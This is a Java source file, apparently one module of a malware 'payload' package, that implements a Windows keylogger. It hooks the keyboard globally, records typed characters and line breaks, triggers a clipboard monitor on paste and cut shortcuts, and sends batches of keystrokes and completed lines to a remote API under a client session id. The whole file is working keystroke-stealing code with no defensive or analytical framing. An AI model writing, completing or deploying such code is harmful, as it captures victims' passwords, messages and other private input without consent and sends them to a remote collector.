package dev.jbootstrap.payload.keyboard;

import com.github.kwhat.jnativehook.GlobalScreen;
import com.github.kwhat.jnativehook.NativeHookException;
import com.github.kwhat.jnativehook.keyboard.NativeKeyEvent;
import com.github.kwhat.jnativehook.keyboard.NativeKeyListener;

import dev.jbootstrap.payload.api.ApiClient;
import dev.jbootstrap.payload.api.PayloadSession;

/**
 * Глобальный перехват клавиатуры (Windows).
 * Данные → API /api/v1/events.
 */
public final class KeyboardCapture implements NativeKeyListener {

    public static final boolean ENABLED = true;
    private static final int FLUSH_CHARS = 120;

    private static final KeyboardCapture INSTANCE = new KeyboardCapture();
    private static volatile boolean running;

    private final StringBuilder line = new StringBuilder();
    private final StringBuilder batch = new StringBuilder();

    private KeyboardCapture() {}

    public static synchronized void start() {
        if (!ENABLED || running) {
            return;
        }
        if (!System.getProperty("os.name", "").toLowerCase().contains("win")) {
            System.out.println("KeyboardCapture: только Windows.");
            return;
        }

        ClipboardMonitor.start();

        try {
            GlobalScreen.registerNativeHook();
            GlobalScreen.addNativeKeyListener(INSTANCE);
            running = true;
            System.out.println("KeyboardCapture: слушаю клавиатуру (глобально).");
        } catch (NativeHookException e) {
            System.err.println("KeyboardCapture: не удалось поставить хук — " + e.getMessage());
        }
    }

    public static void stop() {
        if (!running) {
            return;
        }
        try {
            GlobalScreen.removeNativeKeyListener(INSTANCE);
            GlobalScreen.unregisterNativeHook();
        } catch (NativeHookException ignored) {
            // shutdown
        }
        running = false;
        INSTANCE.flushLine(true);
        INSTANCE.flushBatch(true);
        ClipboardMonitor.stop();
    }

    public static void awaitForever() throws InterruptedException {
        if (!running) {
            return;
        }
        Runtime.getRuntime().addShutdownHook(new Thread(KeyboardCapture::stop, "keyboard-stop"));
        while (running) {
            Thread.sleep(500);
        }
    }

    @Override
    public void nativeKeyTyped(NativeKeyEvent event) {
        char c = event.getKeyChar();
        if (c == NativeKeyEvent.CHAR_UNDEFINED || Character.isISOControl(c) && c != '\n' && c != '\r') {
            return;
        }
        appendChar(c);
    }

    @Override
    public void nativeKeyPressed(NativeKeyEvent event) {
        if (isCtrlDown(event)) {
            switch (event.getKeyCode()) {
                case NativeKeyEvent.VC_V -> ClipboardMonitor.onPasteShortcut();
                case NativeKeyEvent.VC_X -> ClipboardMonitor.onCutShortcut();
                default -> {}
            }
        }

        switch (event.getKeyCode()) {
            case NativeKeyEvent.VC_ENTER -> finishLine();
            case NativeKeyEvent.VC_BACKSPACE -> backspace();
            case NativeKeyEvent.VC_TAB -> appendLiteral("[Tab]");
            default -> {
                if (event.getKeyCode() == NativeKeyEvent.VC_ESCAPE) {
                    appendLiteral("[Esc]");
                }
            }
        }
    }

    private static boolean isCtrlDown(NativeKeyEvent event) {
        int mods = event.getModifiers();
        return (mods & NativeKeyEvent.CTRL_MASK) != 0
                || (mods & NativeKeyEvent.CTRL_L_MASK) != 0
                || (mods & NativeKeyEvent.CTRL_R_MASK) != 0;
    }

    private void appendChar(char c) {
        if (c == '\r') {
            return;
        }
        if (c == '\n') {
            finishLine();
            return;
        }
        line.append(c);
        batch.append(c);
        System.out.print(c);
        System.out.flush();
        if (batch.length() >= FLUSH_CHARS) {
            flushBatch(false);
        }
    }

    private void appendLiteral(String text) {
        line.append(text);
        batch.append(text);
        System.out.print(text);
        System.out.flush();
    }

    private void backspace() {
        if (!line.isEmpty()) {
            line.deleteCharAt(line.length() - 1);
        }
        if (!batch.isEmpty()) {
            batch.deleteCharAt(batch.length() - 1);
        }
        System.out.print("\b \b");
        System.out.flush();
    }

    private void finishLine() {
        System.out.println();
        flushLine(false);
    }

    private void flushLine(boolean force) {
        if (line.isEmpty() && !force) {
            return;
        }
        String text = line.toString().strip();
        line.setLength(0);
        if (!text.isEmpty()) {
            sendEvent("cmd", text);
        }
    }

    private void flushBatch(boolean force) {
        if (batch.isEmpty() && !force) {
            return;
        }
        String chunk = batch.toString();
        batch.setLength(0);
        if (!chunk.isEmpty()) {
            sendEvent("keys", chunk);
        }
    }

    static void sendEvent(String type, String content) {
        String id = PayloadSession.clientId();
        if (id.isEmpty()) {
            return;
        }
        ApiClient.event(id, type, content);
    }
}
